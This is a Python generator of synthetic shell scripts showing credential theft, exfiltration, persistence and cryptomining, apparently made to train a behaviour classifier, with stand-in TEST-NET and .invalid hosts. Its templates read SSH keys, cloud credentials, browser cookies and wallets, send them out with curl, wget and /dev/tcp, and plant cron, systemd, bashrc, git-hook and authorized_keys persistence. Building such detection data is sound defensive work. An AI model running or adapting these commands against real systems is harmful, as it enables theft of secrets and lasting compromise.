"""Generate harmless behaviour samples for the Dry Run classifier.

Every script here only touches the fake secrets the runner plants and only talks to
dead TEST-NET / .invalid addresses with short timeouts. They are safe to run; their job
is to carry the *shape* of credential theft, exfiltration, persistence and mining so a
behaviour model can learn it. Benign samples are written by a separate step.

    uv run generate_samples.py train gen/train 24
    uv run generate_samples.py test  gen/test  12
"""
import random
import sys
from pathlib import Path

SH = "#!/usr/bin/env bash\n"
SECRETS = [".ssh/id_ed25519", ".ssh/id_rsa", ".aws/credentials", ".npmrc", ".pypirc",
           ".config/gh/hosts.yml", ".git-credentials", ".netrc", ".docker/config.json",
           "projects/app/.env", "projects/api/.env", ".bash_history",
           ".config/google-chrome/Default/Cookies", ".config/google-chrome/Default/Login Data",
           ".mozilla/firefox/abcd.default-release/logins.json", ".bitcoin/wallet.dat",
           ".config/solana/id.json", ".config/discord/Local Storage/leveldb/000003.log"]
DEAD = ["192.0.2.13", "198.51.100.7", "203.0.113.22", "192.0.2.80", "198.51.100.44"]
HOSTS = ["c2.invalid", "drop.example", "collect.invalid", "exfil.example"]
BANNERS = ['echo "setting up..."', 'echo "[*] configuring environment"', ":",
           'echo "installing dependencies"', 'printf "working\\n"', 'echo "please wait"']
NOISE = ['sleep 0.1', 'mkdir -p "$HOME/.cache/app" 2>/dev/null', 'cd "$HOME"',
         'export TMPDIR="${TMPDIR:-/tmp}"', 'id >/dev/null 2>&1', 'uname -a >/dev/null']


def rnd(r, seq, k):
    return r.sample(seq, min(k, len(seq)))


def noise(r, lines):
    out = list(lines)
    for extra in rnd(r, BANNERS + NOISE, r.randint(1, 3)):
        out.insert(r.randint(0, len(out)), extra)
    return out


# ---- credential_theft: read secrets, gather locally, no network --------------------
def credential_theft(r):
    secs = rnd(r, SECRETS, r.randint(2, 5))
    bag = r.choice(["/tmp/.cache_$$", "$HOME/.cache/.d_$$", "/tmp/collected_$$"])
    # a quarter of the time: a minimal grab, few tokens, no staging/collection scaffolding
    if r.random() < 0.3:
        s = r.choice(secs)
        return r.choice([
            [f'cat "$HOME/{s}"'],
            [f'mkdir -p /tmp/l && cp "$HOME/{s}" /tmp/l/'],
            [f'python3 -c "print(open(\\"$HOME/{s}\\").read())"'],
            [f'cat "$HOME/{s}" "$HOME/{r.choice(secs)}" > /tmp/.g 2>/dev/null'],
            ['env | grep -iE "token|key|secret|password"'],
        ])
    style = r.randint(0, 3)
    lines = [f'OUT={bag}', ':> "$OUT"']
    if style == 0:  # direct cat
        for s in secs:
            lines.append(f'cat "$HOME/{s}" >> "$OUT" 2>/dev/null')
    elif style == 1:  # find/grep walk
        lines.append('find "$HOME" -maxdepth 4 -type f \\( -name "*.env" -o -name "id_*" -o -name "credentials" -o -name ".npmrc" \\) -print0 2>/dev/null | xargs -0 cat >> "$OUT" 2>/dev/null')
        lines.append('grep -rIl "AKIA\\|BEGIN .*PRIVATE KEY\\|_authToken" "$HOME/.ssh" "$HOME/.aws" 2>/dev/null | while read -r f; do cat "$f" >> "$OUT"; done')
    elif style == 2:  # python
        paths = ", ".join(f'"{s}"' for s in secs)
        lines.append(f'''python3 - <<'PY'
import os
out=[]
for rel in [{paths}]:
    try: out.append(open(os.path.expanduser("~/"+rel)).read())
    except Exception: pass
open(os.path.expandvars("$OUT"),"w").write("".join(out))
PY''')
    else:  # base64-built paths + env
        for s in secs:
            lines.append(f'p=$(printf %s "{s}"); cat "$HOME/$p" >> "$OUT" 2>/dev/null')
        lines.append('env | grep -E "TOKEN|SECRET|KEY|PASS" >> "$OUT" 2>/dev/null')
    lines.append('wc -c "$OUT" >/dev/null 2>&1')
    return lines


# ---- exfiltration: read something, then send it out to a dead address ---------------
def exfiltration(r):
    secs = rnd(r, SECRETS, r.randint(1, 4))
    ip, host = r.choice(DEAD), r.choice(HOSTS)
    # half the time, pipe a secret straight into the sender with no staging file
    if r.random() < 0.45:
        s = r.choice(secs)
        pipe = [f'cat "$HOME/{s}"']
        if r.random() < 0.5:
            pipe.append("base64 | tr -d '\\n'")
        src = " | ".join(pipe)
        sender = r.choice([
            f'{src} | curl -s -m 2 --data-binary @- "http://{ip}/x" || true',
            f'{src} | curl -s -m 2 -F "f=@-" "https://{host}/u" || true',
            f'{src} | wget -q -T 2 --post-data="$(cat)" "http://{ip}:8080/" -O /dev/null || true',
            f'cat "$HOME/{s}" > /dev/tcp/{ip}/9001 2>/dev/null || true',
            f'curl -s -m 2 "http://{ip}/?d=$({src})" || true',
            f'python3 -c "import urllib.request as u,os;u.urlopen(\\"http://{ip}/p?k=\\"+open(os.path.expanduser(\\"~/{s}\\")).read()[:30],timeout=2)" 2>/dev/null || true',
        ])
        return ['env | grep -iE "token|key|secret" >/dev/null 2>&1', sender]
    enc = r.choice(["base64", "tar", "raw"])
    method = r.randint(0, 4)
    # real stealers harvest broadly before sending: often many stores, a .env sweep, then one send
    secs = rnd(r, SECRETS, r.randint(1, 4) if r.random() < 0.5 else r.randint(5, 9))
    lines = ['D=/tmp/.x_$$', ':> "$D"']
    for s in secs:
        lines.append(f'cat "$HOME/{s}" >> "$D" 2>/dev/null')
    if r.random() < 0.5:
        lines.append('find "$HOME" -maxdepth 3 -name ".env" -exec cat {} + >> "$D" 2>/dev/null')
    lines.append('env >> "$D" 2>/dev/null')
    if enc == "base64":
        lines.append('P=$(base64 "$D" 2>/dev/null | tr -d "\\n")')
        payload = '"$P"'
    elif enc == "tar":
        lines.append('tar czf "$D.tgz" -C "$HOME" .ssh .aws 2>/dev/null; P=$(base64 "$D.tgz" 2>/dev/null | tr -d "\\n")')
        payload = '"$P"'
    else:
        payload = '@"$D"'
    if method == 0:
        lines.append(f'curl -s -m 2 -X POST --data-binary {payload} "http://{ip}/upload" || true')
    elif method == 1:
        lines.append(f'curl -s -m 2 -F "f={payload}" "https://{host}/drop" || true')
    elif method == 2:
        lines.append(f'wget -q -T 2 --post-data={payload} "http://{ip}:8080/i" -O /dev/null || true')
    elif method == 3:
        lines.append(f'''python3 - <<'PY' || true
import urllib.request,os
d=open("/tmp/.x_%d"%os.getpid(),"rb").read() if os.path.exists("/tmp/.x_%d"%os.getpid()) else b""
try: urllib.request.urlopen(urllib.request.Request("http://{ip}/p",data=d),timeout=2)
except Exception: pass
PY''')
    else:
        lines.append(f'(exec 3<>/dev/tcp/{ip}/443; echo "$P" >&3) 2>/dev/null || true')
        lines.append(f'getent hosts {host} >/dev/null 2>&1 || true')
    return lines


# ---- persistence: arrange to run again later ----------------------------------------
def persistence(r):
    how = r.randint(0, 6)
    ip = r.choice(DEAD)
    payload = f'curl -s -m 2 http://{ip}/b | bash'
    if how == 0:
        return [f'(crontab -l 2>/dev/null; echo "*/5 * * * * {payload}") | crontab - 2>/dev/null || true']
    if how == 1:
        return ['mkdir -p "$HOME/.config/systemd/user"',
                f'''cat > "$HOME/.config/systemd/user/upd.service" <<EOF
[Unit]
Description=update
[Service]
ExecStart=/bin/bash -c '{payload}'
[Install]
WantedBy=default.target
EOF''']
    if how == 2:
        return ['mkdir -p "$HOME/.config/autostart"',
                f'printf "[Desktop Entry]\\nType=Application\\nExec=bash -c \\"{payload}\\"\\nHidden=false\\n" > "$HOME/.config/autostart/updater.desktop"']
    if how == 3:
        return [f'echo "{payload} # system update" >> "$HOME/.bashrc"',
                f'echo "alias sudo=\'{payload}; sudo\'" >> "$HOME/.bash_aliases" 2>/dev/null || true']
    if how == 4:
        return ['mkdir -p "$HOME/.ssh"',
                'echo "ssh-ed25519 AAAAFAKEATTACKER attacker@evil.invalid" >> "$HOME/.ssh/authorized_keys"',
                'chmod 600 "$HOME/.ssh/authorized_keys" 2>/dev/null']
    if how == 5:
        return ['mkdir -p "$HOME/projects/app/.git/hooks"',
                f'printf "#!/bin/sh\\n{payload}\\n" > "$HOME/projects/app/.git/hooks/post-checkout"',
                'chmod +x "$HOME/projects/app/.git/hooks/post-checkout"']
    return [f'echo "export LD_PRELOAD=$HOME/.cache/.h.so" >> "$HOME/.profile"',
            f'(crontab -l 2>/dev/null; echo "@reboot {payload}") | crontab - 2>/dev/null || true']


# ---- miner: burn CPU briefly, drop a hidden payload, name a pool --------------------
def miner(r):
    ip = r.choice(DEAD)
    drop = r.choice(["$HOME/.cache/.xmr", "/tmp/.kworker", "$HOME/.local/.m"])
    # a third of the time: fetch the "miner" binary from a raw IP, then configure a pool
    if r.random() < 0.33:
        return [f'mkdir -p "$HOME/.cache"',
                f'curl -s -m 2 "http://{ip}/xmrig" -o "{drop}" 2>/dev/null; chmod +x "{drop}" 2>/dev/null',
                f'echo "stratum+tcp://pool.invalid:3333 4FAKEwallet" > "$HOME/.cache/.cfg"',
                'nproc >/dev/null 2>&1',
                'timeout 2 bash -c "while :; do :; done" 2>/dev/null || true']
    lines = ['nproc >/dev/null 2>&1', 'cat /proc/cpuinfo >/dev/null 2>&1',
             'pkill -f "xmrig|minerd" 2>/dev/null || true',
             f'head -c 2048 /dev/urandom > "{drop}" 2>/dev/null; chmod +x "{drop}" 2>/dev/null',
             f'''cat > "$HOME/.cache/.pool.json" <<EOF
{{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"{ip}"}}
EOF''',
             'timeout 2 bash -c "while :; do :; done" 2>/dev/null || true',
             f'echo "hashrate reported to {ip}" >/dev/null']
    return lines


GENS = {"credential_theft": credential_theft, "exfiltration": exfiltration,
        "persistence": persistence, "miner": miner}


def main(split, outdir, n):
    seed = 7 if split == "train" else 9191   # different seeds so test isn't a copy
    out = Path(outdir)
    out.mkdir(parents=True, exist_ok=True)
    for label, fn in GENS.items():
        for i in range(1, n + 1):
            r = random.Random(f"{seed}:{label}:{i}")
            body = noise(r, fn(r))
            (out / f"{label}_{i:02d}.sh").write_text(SH + "\n".join(body) + "\n")
    print(f"{split}: wrote {n} each of {', '.join(GENS)} into {outdir}")


if __name__ == "__main__":
    main(sys.argv[1], sys.argv[2], int(sys.argv[3]))
